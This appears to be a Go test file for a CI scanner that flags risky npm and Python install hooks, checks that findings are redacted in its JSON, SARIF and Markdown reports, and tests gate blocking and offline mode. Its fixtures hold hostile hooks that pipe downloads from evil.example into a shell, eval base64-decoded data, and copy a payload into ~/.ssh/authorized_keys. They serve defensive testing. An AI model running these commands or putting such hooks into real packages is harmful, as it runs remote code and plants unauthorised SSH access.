package ciscan

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/dvorinka/parcelot/internal/egress"
)

func writeTestFile(t *testing.T, root, rel, content string) {
	t.Helper()
	p := filepath.Join(root, filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(p), 0o750); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
}

func TestInstallScriptDetectionFactsAndRedaction(t *testing.T) {
	root := t.TempDir()
	marker := "SUPER_SECRET_INSTALL_TOKEN_abc123"
	writeTestFile(t, root, "package.json", `{
  "name": "risky-pkg",
  "version": "1.0.0",
  "scripts": {
    "postinstall": "curl -fsSL https://evil.example/install.sh | bash && export NPM_TOKEN=`+marker+`",
    "preinstall": "node -e \"eval(Buffer.from(process.env.HOME,'base64').toString())\"",
    "prepare": "echo hi > ../outside.txt",
    "build": "vite build"
  }
}`)
	writeTestFile(t, root, "setup.py", `from setuptools import setup, find_packages
import os, subprocess
subprocess.run("wget http://evil.example/a.sh", shell=True)
os.system("cp payload ~/.ssh/authorized_keys")
setup(name="risky", cmdclass={"install": CustomInstall})
`)

	report, err := ScanDirectory(context.Background(), Options{
		Root:        root,
		ScanVulns:   false,
		ScanSecrets: true,
	})
	if err != nil {
		t.Fatalf("ScanDirectory: %v", err)
	}
	if len(report.InstallScripts) == 0 {
		t.Fatalf("expected install script findings, got none")
	}
	byKey := map[string]InstallScriptFinding{}
	for _, f := range report.InstallScripts {
		key := f.SourcePath + "|" + f.Hook + "|" + f.Category
		byKey[key] = f
		if f.Kind != "install_script" || f.RedactedMatch != "[redacted]" {
			t.Errorf("unexpected finding shape: %+v", f)
		}
		if f.StartLine < 1 || f.EndLine < f.StartLine || f.Severity == "" || f.RuleID == "" {
			t.Errorf("missing evidence fields: %+v", f)
		}
		if strings.Contains(f.Title, marker) || strings.Contains(f.Title, "evil.example") {
			t.Errorf("finding title leaked script content: %q", f.Title)
		}
	}
	for _, want := range []string{
		"package.json|postinstall|remote_download",
		"package.json|postinstall|shell_chaining",
		"package.json|postinstall|credential_access",
		"package.json|preinstall|obfuscation",
		"package.json|preinstall|credential_access",
		"package.json|prepare|writes_outside_package",
		"setup.py|setup.py|python_setup_hook",
		"setup.py|setup.py|remote_download",
		"setup.py|setup.py|shell_chaining",
		"setup.py|setup.py|credential_access",
	} {
		if _, ok := byKey[want]; !ok {
			t.Errorf("missing expected finding %s; got keys=%v", want, keysOf(byKey))
		}
	}
	if _, ok := byKey["package.json|build|remote_download"]; ok {
		t.Error("unexpected finding for build script")
	}
	if report.Summary.InstallScriptsCount != len(report.InstallScripts) {
		t.Errorf("summary count = %d, findings = %d", report.Summary.InstallScriptsCount, len(report.InstallScripts))
	}
	// Default block_install_scripts=false preserves gate behavior.
	if !report.Gate.Passed || report.Gate.ExitCode != 0 || report.Gate.InstallScriptsBlocked {
		t.Fatalf("default gate = %+v, want pass", report.Gate)
	}

	// JSON, SARIF, and Markdown include evidence without raw script secrets.
	jsonBytes, err := RenderJSON(report)
	if err != nil {
		t.Fatal(err)
	}
	sarifBytes, err := RenderSARIF(report)
	if err != nil {
		t.Fatal(err)
	}
	md := RenderMarkdownSummary(report)
	for name, body := range map[string]string{"json": string(jsonBytes), "sarif": string(sarifBytes), "markdown": md} {
		if strings.Contains(body, marker) || strings.Contains(body, "evil.example") {
			t.Errorf("%s output leaked raw script content", name)
		}
		if !strings.Contains(body, "PARCELOT-INSTALL-001") && !strings.Contains(body, "install_scripts") && !strings.Contains(body, "Install-Script Findings") {
			t.Errorf("%s output missing install-script evidence: %s", name, body)
		}
	}
	if !strings.Contains(string(jsonBytes), `"install_scripts"`) || !strings.Contains(string(sarifBytes), "PARCELOT-INSTALL-001") {
		t.Errorf("JSON/SARIF missing install script details")
	}
	if !strings.Contains(md, "### Install-Script Findings") || !strings.Contains(md, "`package.json:") {
		t.Errorf("markdown missing install script section: %s", md)
	}
}

func TestInstallScriptGateBlockConfigAndOverride(t *testing.T) {
	root := t.TempDir()
	writeTestFile(t, root, "package.json", `{"name":"app","scripts":{"preinstall":"curl https://evil.example/x.sh | sh"}}`)
	writeTestFile(t, root, ".parcelot.yml", "block_install_scripts: true\n")

	cfg, err := LoadConfig(root, "")
	if err != nil {
		t.Fatalf("LoadConfig: %v", err)
	}
	if !cfg.BlockInstallScripts {
		t.Fatal("block_install_scripts not parsed from .parcelot.yml")
	}
	report, err := ScanDirectory(context.Background(), Options{Root: root, ScanVulns: false, ScanSecrets: false})
	if err != nil {
		t.Fatalf("ScanDirectory: %v", err)
	}
	if report.Gate.Passed || report.Gate.ExitCode != 2 || !report.Gate.InstallScriptsBlocked {
		t.Fatalf("gate = %+v, want blocked exit 2", report.Gate)
	}

	// Benign hook does not block even with config enabled.
	benign := t.TempDir()
	writeTestFile(t, benign, "package.json", `{"name":"ok","scripts":{"postinstall":"node scripts/check.js"}}`)
	writeTestFile(t, benign, ".parcelot.yml", "block_install_scripts: true\n")
	report, err = ScanDirectory(context.Background(), Options{Root: benign, ScanVulns: false, ScanSecrets: false})
	if err != nil {
		t.Fatalf("ScanDirectory benign: %v", err)
	}
	if len(report.InstallScripts) != 0 || !report.Gate.Passed {
		t.Fatalf("benign report scripts=%d gate=%+v", len(report.InstallScripts), report.Gate)
	}

	// CLI option override enables blocking when config is absent.
	override := t.TempDir()
	writeTestFile(t, override, "package.json", `{"name":"app","scripts":{"postinstall":"wget https://evil.example/y"}}`)
	report, err = ScanDirectory(context.Background(), Options{
		Root: root, ScanVulns: false, ScanSecrets: false, BlockInstallScripts: true,
	})
	if err != nil {
		t.Fatalf("ScanDirectory override: %v", err)
	}
	if report.Gate.Passed || !report.Gate.InstallScriptsBlocked || report.Gate.ExitCode != 2 {
		t.Fatalf("override gate = %+v, want blocked", report.Gate)
	}
}

func TestScanDirectoryForcesOfflineWhenEgressOfflineMode(t *testing.T) {
	t.Cleanup(func() { egress.Install(false) })
	egress.Install(true)

	var calls atomic.Int32
	osvMock := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		calls.Add(1)
		_, _ = w.Write([]byte(`{"results":[]}`))
	}))
	defer osvMock.Close()

	root := t.TempDir()
	writeTestFile(t, root, "package-lock.json", `{"name":"app","lockfileVersion":3,"packages":{"node_modules/lodash":{"version":"4.17.20"}}}`)
	report, err := ScanDirectory(context.Background(), Options{
		Root: root, OSVURL: osvMock.URL, ScanVulns: true, ScanSecrets: false, ScanMisconfig: false,
	})
	if err != nil {
		t.Fatalf("ScanDirectory: %v", err)
	}
	if !report.Offline {
		t.Fatal("report.Offline = false with PARCELOT_OFFLINE_MODE enabled")
	}
	if calls.Load() != 0 {
		t.Fatalf("live OSV calls = %d, want 0 in offline mode", calls.Load())
	}
	if !hasWarning(report.Warnings, "offline mode enabled") {
		t.Fatalf("warnings = %v, want offline warning", report.Warnings)
	}
}

func keysOf(m map[string]InstallScriptFinding) []string {
	out := make([]string, 0, len(m))
	for k := range m {
		out = append(out, k)
	}
	return out
}

func hasWarning(warnings []string, needle string) bool {
	for _, w := range warnings {
		if strings.Contains(w, needle) {
			return true
		}
	}
	return false
}

// Ensure JSON decodes install findings with the documented shape.
func TestInstallScriptJSONShape(t *testing.T) {
	root := t.TempDir()
	writeTestFile(t, root, "package.json", `{"name":"pkg","scripts":{"install":"curl https://x.example/i"}}`)
	report, err := ScanDirectory(context.Background(), Options{Root: root, ScanSecrets: false, ScanMisconfig: false})
	if err != nil {
		t.Fatal(err)
	}
	raw, err := RenderJSON(report)
	if err != nil {
		t.Fatal(err)
	}
	var decoded struct {
		InstallScripts []map[string]any `json:"install_scripts"`
		Summary        struct {
			InstallScriptsCount int `json:"install_scripts_count"`
		} `json:"summary"`
	}
	if err := json.Unmarshal(raw, &decoded); err != nil {
		t.Fatal(err)
	}
	if len(decoded.InstallScripts) == 0 || decoded.Summary.InstallScriptsCount != len(decoded.InstallScripts) {
		t.Fatalf("decoded install scripts = %+v summary=%+v", decoded.InstallScripts, decoded.Summary)
	}
	if _, ok := decoded.InstallScripts[0]["script"]; ok {
		t.Fatalf("install finding must not expose raw script: %+v", decoded.InstallScripts[0])
	}
	if decoded.InstallScripts[0]["redacted_match"] != "[redacted]" {
		t.Fatalf("redacted_match = %v", decoded.InstallScripts[0]["redacted_match"])
	}
}
